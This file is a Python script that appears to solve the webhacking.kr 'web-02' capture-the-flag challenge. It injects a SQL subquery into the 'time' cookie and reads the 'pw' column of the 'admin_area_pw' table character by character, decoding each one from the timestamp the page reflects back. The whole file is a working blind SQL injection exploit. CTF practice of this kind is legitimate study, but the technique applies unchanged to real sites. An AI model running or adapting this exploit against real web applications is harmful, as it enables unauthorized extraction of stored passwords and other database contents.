import requests

url = 'https://webhacking.kr/challenge/web-02/'

cookie = {
	"PHPSESSID": "YOUR_PHPSESSID",
	"time": "",
}

payload = "(select ascii(substring({}, {}, 1)) from {})"
table_name = "admin_area_pw"
column_name = "pw"
data = ""

for i in range(1, 18):
    cookie["time"] = payload.format(column_name, i, table_name)
    r = requests.get(url, cookies=cookie)
    res = r.text
    time = res.split("\n")[1]
    ascii_code = int(time[14:16]) * 60 + int(time[17:19])
    data += chr(ascii_code)
    print(data)

print(f"Data found: {data}")



